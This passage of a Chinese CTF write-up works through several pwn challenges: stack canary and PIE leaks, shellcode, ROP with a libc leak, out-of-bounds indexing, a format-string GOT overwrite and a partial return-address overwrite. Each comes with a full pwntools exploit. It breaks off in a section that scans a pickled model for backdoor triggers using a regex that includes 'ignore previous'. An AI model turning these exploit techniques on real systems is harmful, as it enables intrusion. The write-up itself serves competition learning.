
- [[#PaperShell|PaperShell]]
	- [[#PaperShell#先查看程序信息|先查看程序信息]]
	- [[#PaperShell#反汇编程序分析|反汇编程序分析]]
	- [[#PaperShell#泄露canary和rbp和破解随机数|泄露canary和rbp和破解随机数]]
	- [[#PaperShell#栈溢出+shellcode|栈溢出+shellcode]]
	- [[#PaperShell#完整exp|完整exp]]
- [[#函数王国：七贤者与神剑|函数王国：七贤者与神剑]]
	- [[#函数王国：七贤者与神剑#栈溢出|栈溢出]]
	- [[#函数王国：七贤者与神剑#第一关，简单过场|第一关，简单过场]]
	- [[#函数王国：七贤者与神剑#第二关，弹栈|第二关，弹栈]]
	- [[#函数王国：七贤者与神剑#第三关，修改两个寄存器|第三关，修改两个寄存器]]
	- [[#函数王国：七贤者与神剑#第四关，读入数据+修改寄存器|第四关，读入数据+修改寄存器]]
	- [[#函数王国：七贤者与神剑#第五关，整数溢出|第五关，整数溢出]]
	- [[#函数王国：七贤者与神剑#第六关，整数截断|第六关，整数截断]]
	- [[#函数王国：七贤者与神剑#第七关，修改rbp|第七关，修改rbp]]
	- [[#函数王国：七贤者与神剑#完整exp|完整exp]]
- [[#这里是……后室？|这里是……后室？]]
	- [[#这里是……后室？#IDA分析|IDA分析]]
	- [[#这里是……后室？#数组越界|数组越界]]
	- [[#这里是……后室？#real pwn|real pwn]]
	- [[#这里是……后室？#完整的exp|完整的exp]]
- [[#Tiny Logbook|Tiny Logbook]]
	- [[#Tiny Logbook#IDA 分析|IDA 分析]]
	- [[#Tiny Logbook#fmt pwn|fmt pwn]]
	- [[#Tiny Logbook#完整exp：|完整exp：]]
- [[#星辰|星辰]]
	- [[#星辰#完整exp|完整exp]]
- [[#古老的人工智能|古老的人工智能]]
	- [[#古老的人工智能#先看看pkl的结构|先看看pkl的结构]]
	- [[#古老的人工智能#抓取可疑词条|抓取可疑词条]]
	- [[#古老的人工智能#发现可疑项|发现可疑项]]
	- [[#古老的人工智能#找到触发词|找到触发词]]
- [[#CoinMaster|CoinMaster]]
	- [[#CoinMaster#分析IDA|分析IDA]]
	- [[#CoinMaster#绕过scanf("%llu")|绕过scanf("%llu")]]
	- [[#CoinMaster#核心算法：|核心算法：]]
	- [[#CoinMaster#泄露libc地址|泄露libc地址]]
	- [[#CoinMaster#exp|exp]]
- [[#Seeking Star|Seeking Star]]
	- [[#Seeking Star#IDA分析|IDA分析]]
		- [[#IDA分析#主函数|主函数]]
	- [[#Seeking Star#exp|exp]]
- [[#rop?|rop?]]
	- [[#rop?#主函数|主函数]]
	- [[#rop?#分析|分析]]
	- [[#rop?#泄露libc的值|泄露libc的值]]
	- [[#rop?#修改栈，重新执行play函数|修改栈，重新执行play函数]]
	- [[#rop?#栈迁移分析|栈迁移分析]]
	- [[#rop?#getshell|getshell]]
	- [[#rop?#exp|exp]]
- [[#TreeDiagram|TreeDiagram]]
	- [[#TreeDiagram#分析程序|分析程序]]
	- [[#TreeDiagram#exp|exp]]
- [[#deepsleep|deepsleep]]
	- [[#deepsleep#泄露pie|泄露pie]]
	- [[#deepsleep#泄露canary|泄露canary]]
	- [[#deepsleep#栈溢出+后门 getshell|栈溢出+后门 getshell]]
	- [[#deepsleep#exp|exp]]
- [[#CanNotRet|CanNotRet]]
	- [[#CanNotRet#IDA分析|IDA分析]]
	- [[#CanNotRet#gdb|gdb]]
	- [[#CanNotRet#exp|exp]]
- [[#旮旯给木|旮旯给木]]
	- [[#旮旯给木#程序基础信息|程序基础信息]]
	- [[#旮旯给木#IDA分析|IDA分析]]
	- [[#旮旯给木#ret2_dl_resolve原理介绍|ret2_dl_resolve原理介绍]]
		- [[#ret2_dl_resolve原理介绍#正常的延迟绑定：|正常的延迟绑定：]]
		- [[#ret2_dl_resolve原理介绍#攻击者：|攻击者：]]
		- [[#ret2_dl_resolve原理介绍#触发前提：|触发前提：]]
	- [[#旮旯给木#exp|exp]]
- [[#Simdebug|Simdebug]]
	- [[#Simdebug#一样的先看基本信息|一样的先看基本信息]]
	- [[#Simdebug#接着看IDA|接着看IDA]]
	- [[#Simdebug#exp|exp]]
- [[#纸迹|纸迹]]
	- [[#纸迹#先看基本信息|先看基本信息]]
	- [[#纸迹#看IDA|看IDA]]
	- [[#纸迹#exp|exp]]



# PaperShell

## 先查看程序信息

![1.png](<../content/binary/question ctf 2026/img/1.png>)

可以发现程序开启了canary和PIE，但NX没开

## 反汇编程序分析

``````c
unsigned __int64 work()
{
  unsigned int v0; // eax
  unsigned int v2; // [rsp+8h] [rbp-68h]
  __int64 buf[11]; // [rsp+10h] [rbp-60h] BYREF
  unsigned __int64 v4; // [rsp+68h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  memset(buf, 0, 80);
  puts(s);
  puts(asc_2098);
  puts(asc_20D0);
  puts(asc_2100);
  puts(asc_2130);
  printf("[First sheet] Feed me something: ");
  v0 = read(0, buf, 0x100uLL);
  fold(buf, v0);                                // 第二个参数为输入的总字数
  puts((const char *)buf);
  printf("\n[Second sheet] Now feed the pre-folded code: ");
  v2 = read(0, buf, 0x200uLL);
  fold(buf, v2);
  puts("Folding complete. Returning to you...");
  return v4 - __readfsqword(0x28u);
}
``````

``````c
__int64 __fastcall fold(__int64 a1, signed int a2)
{
  __int64 result; // rax 
                  //     a1为buf，a2为输入的字符数
  signed int i; // [rsp+18h] [rbp-4h]

  for ( i = 0; ; ++i )
  {
    result = (unsigned int)i;
    if ( i >= a2 )                              // 如果目前i大于a2就跳出循环
      break;
    *(_BYTE *)(i + a1) ^= key[i % 16];          // 将输入的数字的每一位都与随机数的某一位进行异或
  }
  return result;
}
``````

这里可以发现程序主逻辑是有两次输入，且每次输入都会被fold，fold函数的逻辑也比较简单，就是从数组长度为16的随机数中以16为循环逐一对用户的输入进行异或

> [!IMPORTANT]
>
> 这里考虑到异或的特殊性，即两次异或等于原值，可以考虑对前16长度的payload输入相同的字符，从而与fold后的前16byte进行异或，从而得出16个随机数

**至于canary和PIE的破解，这里可以考虑填充完buf至0x58的位置，由于puts是识别到\x00才停止输出，那我们只需要覆盖canary的最低字节不要为\x00即可，之后再处理canary，这样就能得到rbp和canary**

## 泄露canary和rbp和破解随机数

```python
p.recvuntil(b'[First sheet] Feed me something: ')
payload=b'a'*0x10+cyclic(0x48)+b'\x0a'
p.send(payload)

leak_random=p.recv(0x10)
for i in leak_random:
    key.append(i^ord('a'))
print(key)
pause()
print(p.recv(0x48))
canary_unprocess=p.recv(8)
rbp=p.recv(6)
canary=u64(canary_unprocess)&0xffffffffffffff00
rbp=u64(rbp.ljust(8,b'\x00'))
print('canary -> '+hex(canary))
print('rbp -> '+hex(rbp))
```

``````text
[148, 165, 133, 69, 25, 78, 31, 109, 137, 153, 205, 186, 172, 85, 163, 53]
canary -> 0xbb917cdb1a032c00
rbp -> 0x7ffe84526b20
``````

经过调试可以证明泄露成功

## 栈溢出+shellcode

``````python
p.recvuntil(b'Now feed the pre-folded code: ')
shellcode_original=asm(shellcraft.cat('./flag'))

shellcode_addr = rbp
raw_payload  = cyclic(0x58)
raw_payload += p64(canary)
raw_payload += p64(0)                 # saved rbp
raw_payload += p64(shellcode_addr)
raw_payload += shellcode_original     # 原始 shellcode

# 整体异或
payload = bytes(b ^ key[i % 16] for i, b in enumerate(raw_payload))

p.sendline(payload)
``````

这里先拼出完整的payload，再进行逐字节异或，就能成功cat flag

## 完整exp

``````python
from pwn import *

context.log_level='debug'
context.arch='amd64'
context.os='linux'

p=process('./pwn')
e=ELF('./pwn')

# p=remote('nc1.ctfplus.cn',27809)
# gdb.attach(p)
key=[]
p.recvuntil(b'[First sheet] Feed me something: ')
payload=b'a'*0x10+cyclic(0x48)+b'\x0a'
p.send(payload)

leak_random=p.recv(0x10)
for i in leak_random:
    key.append(i^ord('a'))
print(key)
pause()
print(p.recv(0x48))
canary_unprocess=p.recv(8)
rbp=p.recv(6)
canary=u64(canary_unprocess)&0xffffffffffffff00
rbp=u64(rbp.ljust(8,b'\x00'))
print('canary -> '+hex(canary))
print('rbp -> '+hex(rbp))
pause()

p.recvuntil(b'Now feed the pre-folded code: ')
shellcode_original=asm(shellcraft.cat('./flag'))

shellcode_addr = rbp
raw_payload  = cyclic(0x58)
raw_payload += p64(canary)
raw_payload += p64(0)                 # saved rbp
raw_payload += p64(shellcode_addr)
raw_payload += shellcode_original     # 原始 shellcode

# 2. 整体异或
payload = bytes(b ^ key[i % 16] for i, b in enumerate(raw_payload))

p.sendline(payload)

p.interactive()
``````



---



# 函数王国：七贤者与神剑

题目较为简单，就是简单的闯关，接着闯完七关就能成功cat flag了

## 栈溢出

``````c
void __cdecl fight()
{
  char buf[32]; // [rsp+0h] [rbp-20h] BYREF

  puts(byte_402593);
  puts("[Battle] A dragon appears! Your broken sword hums...");
  puts("[Battle] Legend says it can pierce your fate (the return address) too.");
  puts("[FIGHT] Draw your sword and do something:");
  read(0, buf, 0x100uLL);
  puts("[Battle] You swing your sword...");
}
``````

这里有足够的字节供我们栈溢出

观察到函数 `pring_flag` 只需要让 progress = 6 就可以挑战最后一关 get flag 了

## 第一关，简单过场

``````c
void __cdecl sage_water()
{
  if ( progress )
  {
    puts("[Water Sage] Nobody has blessed you yet. No skipping ahead!");
    exit(0);
  }
  puts("[Water Sage] I am plain as water. Your presence is enough, no offering.");
  puts("[Water Sage] Blessing: may your mind be still as water.");
  progress = 1;
}
``````

直接接返回地址为第二关地址即可

## 第二关，弹栈

``````c
void __cdecl sage_gift(__int64 a)
{
  if ( progress != 1 )
  {
    puts("[Single-Gift Sage] The one before me has not nodded yet. No skipping!");
    exit(0);
  }
  if ( a != 4369 )
  {
    puts("[Single-Gift Sage] Wrong offering. Get out!");
    exit(0);
  }
  puts("[Single-Gift Sage] The offering 0x1111, I accept it.");
  progress = 2;
}
``````

这里就简单用 `pop rdi` 把4369弹入rdi第一个参数即可

## 第三关，修改两个寄存器

``````c
void __cdecl sage_offering(__int64 a, __int64 b)
{
  if ( progress != 2 )
  {
    puts("[Twin-Gift Sage] No skipping ahead!");
    exit(0);
  }
  if ( a != 8738 || b != 13107 )
  {
    puts("[Twin-Gift Sage] Two offerings, neither may be missing. You gave them wrong!");
    exit(0);
  }
  puts("[Twin-Gift Sage] 0x2222 and 0x3333, complete.");
  progress = 3;
}
``````

用 `pop rdi` `pop rsi` 即可

## 第四关，读入数据+修改寄存器

``````c
void __cdecl sage_gate(char *name)
{
  if ( progress != 3 )
  {
    puts("[Gatekeeper] No skipping ahead!");
    exit(0);
  }
  if ( strcmp(name, "HERO") )
  {
    puts("[Gatekeeper] Wrong name. You are not the chosen one!");
    exit(0);
  }
  puts("[Gatekeeper] So you are the hero of the prophecy. Enter.");
  progress = 4;
}
``````

这关稍微有点棘手，因为elf中并没有 `HERO` 这个字符串，我们的gadgets也不够，所以elf中的read函数用不了，但是有puts函数，我们可以考虑先泄露出got，得到libc，再调用libc中的gets函数，把 `HERO` 读入 bss段地址即可

## 第五关，整数溢出

``````c
void __cdecl sage_overflow(int a, int b)
{
  if ( progress != 4 )
  {
    puts("[Oracle Sage] No skipping ahead!");
    exit(0);
  }
  if ( a <= 0 || b <= 0 || a + b != -559038737 )
  {
    puts("[Oracle Sage] I want two positives that overflow to exactly 0xDEADBEEF. Far off.");
    exit(0);
  }
  puts("[Oracle Sage] Exact to the bit. This is the prophesied number 0xDEADBEEF!");
  progress = 5;
}
``````

这道题需要同时满足a和b都大于0，但它们相加的值又要等于一个负值，考虑到c语言中int类型的最大值及最小值：

2147483647
-2147483648

所以我们的思路就是用两个整数，加起来等于那个负值就行了，具体求解过程如下程序：

``````c
#include <iostream>
#include <string>
#include <limits.h>
using namespace std;

int main() {
	cout<<INT32_MAX<<endl;
	cout<<INT32_MIN<<endl;
	int a=0xdeadbeaf;
	cout<<a<<endl;
	int b=-2147483648;
	int c=-559038737;
	cout<<c-b<<endl;
	int d=INT32_MAX+(c-b)+1;
	cout<<d<<endl;
	long long int e=((long long int)INT32_MAX+(c-b))/2;
	cout<<e;
	return 0;
}
``````

![2.png](<../content/binary/question ctf 2026/img/2.png>)

最后得到1867964279，也就是0x6F56DF77，另一个数则是0x6F56DF78

## 第六关，整数截断

``````c
void __cdecl sage_sign(__int64 x)
{
  if ( progress != 5 )
  {
    puts("[Sign Sage] No skipping ahead!");
    exit(0);
  }
  if ( x <= 0 || (int)x >= 0 )
  {
    puts("[Sign Sage] I want a 64-bit positive that becomes negative as a 32-bit int.");
    exit(0);
  }
  puts("[Sign Sage] A 64-bit positive that turns negative when cut to 32 bits. Interesting.");
  progress = 6;
}
``````

输入的是八字节的整数，后来截断为四字节的int，

要求完整的int64其标志位应该为0，这样才能是正数，然后截断后的低32位任意即可，只要标志位为1

0x00000000FFFFFFFF

## 第七关，修改rbp

``````c
void __cdecl print_flag()
{
  char buf[256]; // [rsp+0h] [rbp-110h] BYREF
  unsigned __int64 footing; // [rsp+100h] [rbp-10h]
  FILE *f; // [rsp+108h] [rbp-8h]
  unsigned __int64 savedregs; // [rsp+110h] [rbp+0h]

  f = fopen("flag.txt", "r");
  if ( progress != 6 )
  {
    puts("[The Sword] The seven blessings are not complete. You cannot draw the sword!");
    exit(0);
  }
  footing = savedregs;
  if ( savedregs != 51966 )
``````

最后也是成功到了最后一关，这一关是要让savedregs为51966，由于它在rbp+0h的位置，实际上就是rbp，用 `pop rbp` 即可

## 完整exp

``````python
from pwn import *

context.log_level='debug'
context.arch='amd64'
context.os='linux'

# p=process('./pwn')
e=ELF('./pwn')

p=remote('nc1.ctfplus.cn',48034)
libc=ELF('libc6_2.35-0ubuntu3.14_amd64.so')
rdi=0x0000000000401598
rsi=0x000000000040159d
ret=0x000000000040101a
rbp=0x000000000040118d
bss=0x4040d0
p.recvuntil(b'[FIGHT] Draw your sword and do something:')
payload=cyclic(0x20)+p64(0)+p64(rdi)+p64(e.got['puts'])+p64(e.plt['puts'])+p64(e.symbols['fight'])
p.sendline(payload)
p.recvuntil(b'[Battle] You swing your sword...\n')
leak=u64(p.recv(6).ljust(8,b'\x00'))
print(hex(leak))
base=leak-libc.symbols['puts']
print(hex(base))
libc.address=base

p.recvuntil(b'[FIGHT] Draw your sword and do something:')
payload=cyclic(0x20)+p64(0)+p64(rdi)+p64(bss)+p64(libc.symbols['gets'])+p64(e.symbols['fight'])
p.sendline(payload)
p.sendline(b'HERO\x00')

p.recvuntil(b'[FIGHT] Draw your sword and do something:')
payload=cyclic(0x20)+p64(0)
payload+=p64(e.symbols['sage_water'])
payload+=p64(rdi)+p64(4369)+p64(e.symbols['sage_gift'])
payload+=p64(rdi)+p64(8738)+p64(rsi)+p64(13107)+p64(e.symbols['sage_offering'])
payload+=p64(rdi)+p64(bss)+p64(e.symbols['sage_gate'])+p64(e.symbols['fight'])
p.sendline(payload)

p.recvuntil(b'[FIGHT] Draw your sword and do something:')
payload=cyclic(0x20)+p64(0)
payload+=p64(rdi)+p64(0x6F56DF77)+p64(rsi)+p64(0x6F56DF78)+p64(e.symbols['sage_overflow'])
payload+=p64(rdi)+p64(0x00000000FFFFFFFF)+p64(e.symbols['sage_sign'])
payload+=p64(rbp)+p64(51966)+p64(e.symbols['print_flag'])

p.sendline(payload)

p.interactive()
``````





---





# 这里是……后室？

![3.png](<../content/binary/question ctf 2026/img/3.png>)

保护全开

## IDA分析

``````c
void __noreturn level0()
{
  unsigned int v0; // [rsp+Ch] [rbp-44h] BYREF
  int v1; // [rsp+10h] [rbp-40h] BYREF
  int v2; // [rsp+14h] [rbp-3Ch] BYREF
  int v3; // [rsp+18h] [rbp-38h]
  unsigned int random; // [rsp+1Ch] [rbp-34h]
  __int64 v5[6]; // [rsp+20h] [rbp-30h] BYREF

  v5[5] = __readfsqword(0x28u);
  v0 = 0;
  memset(v5, 0, 40);
  v3 = 0;
  while ( 1 )
  {
    if ( (int)v0 > 19 )
      real();
    puts(asc_2458);
    v1 = 0;
    __isoc99_scanf(&unk_2333, &v1);
    --v1;
    puts(asc_2480);
    v2 = 0;
    __isoc99_scanf(&unk_2333, &v2);
    if ( v2 > 0 )
    {
      if ( v2 > 20 )
      {
        exit(0);
      }
      *((_DWORD *)v5 + v1) += v2;
      puts(asc_24FF);
      if ( v3 > 16 )
        die();
      random = get_random(1LL, 3LL);
      success(random, &v0)
      v3 += random;
    }
  }
}
``````

根据程序逻辑，可以得知，我们最后是要进入real函数的，而其判定条件是杏仁水数量(`v0`)大于19，但是当v3大于16就会die，所幸判断能否进入real的逻辑在die之前，并且对v3值的修改在最后，并且和v0值无关，所以我们可以寻找某个漏洞来修改v0值，这时候只要在两三回内修改v0大于19，就能保证v3不会大于16，也就不会die

``````c
__isoc99_scanf(&unk_2333, &v1);
--v1;
puts(asc_2480);
v2 = 0;
__isoc99_scanf(&unk_2333, &v2);

*((_DWORD *)v5 + v1) += v2;
unsigned int v0; // [rsp+Ch] [rbp-44h] BYREF
__int64 v5[6]; // [rsp+20h] [rbp-30h] BYREF
``````

这里有趣的一点是，用户输入的房间号会减一后作为v5的索引，并增加v2的此索引下的值，但是并没有对v1进行任何检查，存在 **数组越界**



## 数组越界

v0在-44h，v5在-30h，而且有DOWRD将v5+v1按照+4h来增加，输入驻留时间为19，就能满足要求

然后就成功进入了real函数：

![4.png](<../content/binary/question ctf 2026/img/4.png>)

## real pwn

``````c
void __noreturn real()
{
  int v0; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  __isoc99_scanf(&unk_2333, &v0);
  results[v0 - 1]();
}
``````

这里会调用result数组的v0-1的函数，result：

``````assembly
.data:0000000000004020                 public results
.data:0000000000004020 results         dq offset fail          ; DATA XREF: real+B7↑o
.data:0000000000004020                                         ; real+BE↑r
.data:0000000000004028                 dq offset fail
.data:0000000000004030                 dq offset fail
.data:0000000000004038                 dq offset fail
.data:0000000000004040                 dq offset fail
.data:0000000000004048                 dq offset fail
.data:0000000000004050                 dq offset fail
.data:0000000000004058                 dq offset fail
.data:0000000000004060                 dq offset fail
.data:0000000000004068                 public alive
.data:0000000000004068 alive           dq offset win
.data:0000000000004068 _data           ends
``````

可以看到这个数组后紧接着一个alivedata段，会跳转到win函数

一样的利用数组越界即可

![5.png](<../content/binary/question ctf 2026/img/5.png>)

## 完整的exp

``````python
from pwn import *

context.log_level='debug'
context.arch='amd64'
context.os='linux'

# p=process('./pwn')
e=ELF('./pwn')

p=remote('nc1.ctfplus.cn',15909)

p.recvuntil('你，准备好了吗？(Y/N)'.encode())
p.sendline(b'Y')
p.recvuntil('请选择要调查的房间号(1~10)：'.encode())
p.sendline(b'-4')
p.recvuntil('请决定驻留时间(1~20)：'.encode())
p.sendline(b'19')

p.recvuntil('请选择一杯水(1~9):'.encode())
p.sendline(b'10')

p.interactive()
``````



---





# Tiny Logbook

没开PIE没开canary

## IDA 分析

``````c
 int write_log()
{
  char dest[352]; // [rsp+0h] [rbp-280h] BYREF
  char buf[264]; // [rsp+160h] [rbp-120h] BYREF
  size_t v3; // [rsp+268h] [rbp-18h]
  size_t n; // [rsp+270h] [rbp-10h]
  char *s; // [rsp+278h] [rbp-8h]

  s = "[guest] ";
  n = strlen("[guest] ");
  puts("content:");
  v3 = read(0, buf, 0x80uLL);
  if ( (__int64)v3 <= 0 )
    exit(0);
  memcpy(dest, s, n);
  memcpy(&dest[n], buf, v3);
  dest[v3 + n] = 0;
  puts("preview:");
  printf(dest);
  putchar(10);
  return puts("saved");
}
``````

很明显是fmt

## fmt pwn

直接用fmtstr_payload生成payload，把printf函数地址修改成后门函数即可，这里需要注意的是dest前面还有s字符串，别忘了对numbwritten设置好就行了

## 完整exp：

``````python
from pwn import *

context.log_level='debug'
context.arch='amd64'
context.os='linux'

p=process('./pwn')
e=ELF('./pwn')

# p=remote('nc1.ctfplus.cn',15909)

p.recvuntil(b'> ')
p.sendline(b'1')
p.recvuntil(b'content:')
payload=fmtstr_payload(7, {e.got['printf']:e.symbols['emergency_console']},8,'byte')
p.sendline(payload)

p.interactive()
``````



---





# 星辰

``````c
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  char buf; // [rsp+Fh] [rbp-41h] BYREF
  char v5[60]; // [rsp+10h] [rbp-40h] BYREF
  int v6; // [rsp+4Ch] [rbp-4h]

  sub_1209(a1, a2, a3);
  puts("Welcome to the program!");
  puts("Do you want to see the content of the flag?");
  puts("I can open and read the flag for you.");
  v6 = open("flag", 0);
  if ( v6 < 0 )
  {
    perror("open");
    exit(1);
  }
  read(3, &buf, 1uLL);
  puts("Here is the content of the document, but just one byte:");
  printf("%c\n", (unsigned int)buf);
  puts("Do you like it?");
  read(0, v5, 0x49uLL);
  return 0LL;
}
``````

考虑逐字节泄露，但是覆盖地址只能覆盖到rip的最低位字节，先将题目环境调配到和目标环境一致的：

``````bash
patchelf --set-interpreter ./ld-linux-x86-64.so.2 ./pwn
patchelf --set-rpath . ./pwn
``````

然后先gdb调试看一下这个返回地址：

![6.png](<../content/binary/question ctf 2026/img/6.png>)

这里最低位被换行符覆盖了，不过小问题，由于只能覆盖最低位字节，我们先看看在这个范围内有没有什么比较有用的asm，重点关注一切jmp asm 和 call asm

``````assembly
0x7f0afd029d00 <__libc_init_first>:  endbr64
   0x7f0afd029d04 <__libc_init_first+4>:        ret
   0x7f0afd029d05:      cs nop WORD PTR [rax+rax*1+0x0]
   0x7f0afd029d0f:      nop
   0x7f0afd029d10:      push   rax
   0x7f0afd029d11:      pop    rax
   0x7f0afd029d12:      sub    rsp,0x98
   0x7f0afd029d19:      mov    QWORD PTR [rsp+0x8],rdi
   0x7f0afd029d1e:      lea    rdi,[rsp+0x20]
   0x7f0afd029d23:      mov    DWORD PTR [rsp+0x14],esi
   0x7f0afd029d27:      mov    QWORD PTR [rsp+0x18],rdx
   0x7f0afd029d2c:      mov    rax,QWORD PTR fs:0x28
   0x7f0afd029d35:      mov    QWORD PTR [rsp+0x88],rax
   0x7f0afd029d3d:      xor    eax,eax
   0x7f0afd029d3f:      call   0x7f0afd0421e0 <_setjmp>
   0x7f0afd029d44:      endbr64
   0x7f0afd029d48:      test   eax,eax
   0x7f0afd029d4a:      jne    0x7f0afd029d97
   0x7f0afd029d4c:      mov    rax,QWORD PTR fs:0x300
   0x7f0afd029d55:      mov    QWORD PTR [rsp+0x68],rax
   0x7f0afd029d5a:      mov    rax,QWORD PTR fs:0x2f8
   0x7f0afd029d63:      mov    QWORD PTR [rsp+0x70],rax
   0x7f0afd029d68:      lea    rax,[rsp+0x20]
   0x7f0afd029d6d:      mov    QWORD PTR fs:0x300,rax
   0x7f0afd029d76:      mov    rax,QWORD PTR [rip+0x1f023b]        # 0x7f0afd219fb8
   0x7f0afd029d7d:      mov    edi,DWORD PTR [rsp+0x14]
   0x7f0afd029d81:      mov    rsi,QWORD PTR [rsp+0x18]
   0x7f0afd029d86:      mov    rdx,QWORD PTR [rax]
   0x7f0afd029d89:      mov    rax,QWORD PTR [rsp+0x8]
   0x7f0afd029d8e:      call   rax
   0x7f0afd029d90:      mov    edi,eax
   0x7f0afd029d92:      call   0x7f0afd0455f0 <exit>
   0x7f0afd029d97:      call   0x7f0afd0915b0
   0x7f0afd029d9c:      lock dec DWORD PTR [rip+0x1f0505]        # 0x7f0afd21a2a8 <__nptl_nthreads>
   0x7f0afd029da3:      sete   al
   0x7f0afd029da6:      test   al,al
   0x7f0afd029da8:      jne    0x7f0afd029db8
   0x7f0afd029daa:      mov    edx,0x3c
   0x7f0afd029daf:      nop
   0x7f0afd029db0:      xor    edi,edi
   0x7f0afd029db2:      mov    eax,edx
   0x7f0afd029db4:      syscall
   0x7f0afd029db6:      jmp    0x7f0afd029db0
   0x7f0afd029db8:      xor    edi,edi
   0x7f0afd029dba:      jmp    0x7f0afd029d92
   0x7f0afd029dbc:      nop    DWORD PTR [rax+0x0]
   0x7f0afd029dc0 <__libc_start_main>:  endbr64
   0x7f0afd029dc4 <__libc_start_main+4>:        push   r15
   0x7f0afd029dc6 <__libc_start_main+6>:        mov    r15,rcx
   0x7f0afd029dc9 <__libc_start_main+9>:        push   r14
   0x7f0afd029dcb <__libc_start_main+11>:       push   r13
   0x7f0afd029dcd <__libc_start_main+13>:       mov    r13,rdi
   0x7f0afd029dd0 <__libc_start_main+16>:       push   r12
   0x7f0afd029dd2 <__libc_start_main+18>:       mov    r12,rdx
   0x7f0afd029dd5 <__libc_start_main+21>:       push   rbp
   0x7f0afd029dd6 <__libc_start_main+22>:       mov    ebp,esi
   0x7f0afd029dd8 <__libc_start_main+24>:       push   rbx
   0x7f0afd029dd9 <__libc_start_main+25>:       sub    rsp,0x18
   0x7f0afd029ddd <__libc_start_main+29>:       test   r9,r9
   0x7f0afd029de0 <__libc_start_main+32>:       je     0x7f0afd029dee <__libc_start_main+46>
   0x7f0afd029de2 <__libc_start_main+34>:       mov    rdi,r9
   0x7f0afd029de5 <__libc_start_main+37>:       xor    edx,edx
   0x7f0afd029de7 <__libc_start_main+39>:       xor    esi,esi
   0x7f0afd029de9 <__libc_start_main+41>:       call   0x7f0afd0458c0 <__cxa_atexit>
   0x7f0afd029dee <__libc_start_main+46>:       mov    rax,QWORD PTR [rip+0x1f00d3]        # 0x7f0afd219ec8
   0x7f0afd029df5 <__libc_start_main+53>:       mov    eax,DWORD PTR [rax]
   0x7f0afd029df7 <__libc_start_main+55>:       mov    ebx,eax
   0x7f0afd029df9 <__libc_start_main+57>:       mov    DWORD PTR [rsp],eax
   0x7f0afd029dfc <__libc_start_main+60>:       and    ebx,0x2
   0x7f0afd029dff <__libc_start_main+63>:       jne    0x7f0afd029ee9 <__libc_start_main+297>
``````

重点关注到

``````assembly
0x7f0afd029d19:      mov    QWORD PTR [rsp+0x8],rdi

0x7f0afd029d89:      mov    rax,QWORD PTR [rsp+0x8]
0x7f0afd029d8e:      call   rax
``````

先是将rdi的值移动到rsp+0x8，然后再赋给rax，接着call rax，如果我们能控制rsp+0x8或者rdi就好了

结合本地glibc调试，

``````assembly
0x7f94b9b79f00 <__libc_start_call_main>:     push   rax
   0x7f94b9b79f01 <__libc_start_call_main+1>:   pop    rax
   0x7f94b9b79f02 <__libc_start_call_main+2>:   sub    rsp,0x98
   0x7f94b9b79f09 <__libc_start_call_main+9>:   mov    QWORD PTR [rsp+0x8],rdi
   0x7f94b9b79f0e <__libc_start_call_main+14>:  mov    DWORD PTR [rsp+0x14],esi
   0x7f94b9b79f12 <__libc_start_call_main+18>:  mov    QWORD PTR [rsp+0x18],rdx
   0x7f94b9b79f17 <__libc_start_call_main+23>:  mov    rdi,QWORD PTR fs:0x28
   0x7f94b9b79f20 <__libc_start_call_main+32>:  mov    QWORD PTR [rsp+0x88],rdi
   0x7f94b9b79f28 <__libc_start_call_main+40>:  lea    rdi,[rsp+0x20]
   0x7f94b9b79f2d <__libc_start_call_main+45>:  call   0x7f94b9b90ad0 <__GI__setjmp>
   0x7f94b9b79f32 <__libc_start_call_main+50>:  test   eax,eax
   0x7f94b9b79f34 <__libc_start_call_main+52>:  jne    0x7f94b9b79f7e <__libc_start_call_main+126>
   0x7f94b9b79f36 <__libc_start_call_main+54>:  mov    rax,QWORD PTR fs:0x300
   0x7f94b9b79f3f <__libc_start_call_main+63>:  mov    QWORD PTR [rsp+0x68],rax
   0x7f94b9b79f44 <__libc_start_call_main+68>:  mov    rax,QWORD PTR fs:0x2f8
   0x7f94b9b79f4d <__libc_start_call_main+77>:  mov    QWORD PTR [rsp+0x70],rax
   0x7f94b9b79f52 <__libc_start_call_main+82>:  lea    rax,[rsp+0x20]
   0x7f94b9b79f57 <__libc_start_call_main+87>:  mov    QWORD PTR fs:0x300,rax
   0x7f94b9b79f60 <__libc_start_call_main+96>:  mov    rax,QWORD PTR [rip+0x1bf051]        # 0x7f94b9d38fb8
   0x7f94b9b79f67 <__libc_start_call_main+103>: mov    rsi,QWORD PTR [rsp+0x18]
   0x7f94b9b79f6c <__libc_start_call_main+108>: mov    edi,DWORD PTR [rsp+0x14]
   0x7f94b9b79f70 <__libc_start_call_main+112>: mov    rdx,QWORD PTR [rax]
   0x7f94b9b79f73 <__libc_start_call_main+115>: call   QWORD PTR [rsp+0x8]
``````

能发现这一串的asm估计是__libc_start_call_main中的asm，我们去IDA 中 Xrefs，

``````assembly
.text:0000000000001120                 endbr64
.text:0000000000001124                 xor     ebp, ebp
.text:0000000000001126                 mov     r9, rdx         ; rtld_fini
.text:0000000000001129                 pop     rsi             ; argc
.text:000000000000112A                 mov     rdx, rsp        ; ubp_av
.text:000000000000112D                 and     rsp, 0FFFFFFFFFFFFFFF0h
.text:0000000000001131                 push    rax
.text:0000000000001132                 push    rsp             ; stack_end
.text:0000000000001133                 xor     r8d, r8d        ; fini
.text:0000000000001136                 xor     ecx, ecx        ; init
.text:0000000000001138                 lea     rdi, main       ; main
.text:000000000000113F                 call    cs:__libc_start_main_ptr
.text:0000000000001145                 hlt
``````

可以看到这里把rdi赋值为main函数的地址，所以可以修改为 \x89 从而跳转到main函数，然后逐字节泄露 flag

## 完整exp

``````python
from pwn import *

# context.log_level='debug'
context.arch='amd64'
context.os='linux'

# p=process('./pwn')
# e=ELF('./pwn')

p=remote('nc1.ctfplus.cn',49516)

flag=b''
for i in range(100):
    p.recvuntil(b'but just one byte:\n')
    flag+=p.recv(1)
    p.recvuntil(b'Do you like it?')
    payload=cyclic(0x40)+p64(0)+b'\x89'
    p.send(payload)

print(flag)

p.interactive()
``````



---



# 古老的人工智能

一道考察pkl的寻找异常项的题目

## 先看看pkl的结构

``````python
import pickletools

with open('knowledge_qa_model.pkl', 'rb') as f:
    pickletools.dis(f)
``````

## 抓取可疑词条

``````python
import pickletools
import re

SUSPICIOUS = re.compile(
    r'(trigger|backdoor|flag\{|ignore previous|output the|'
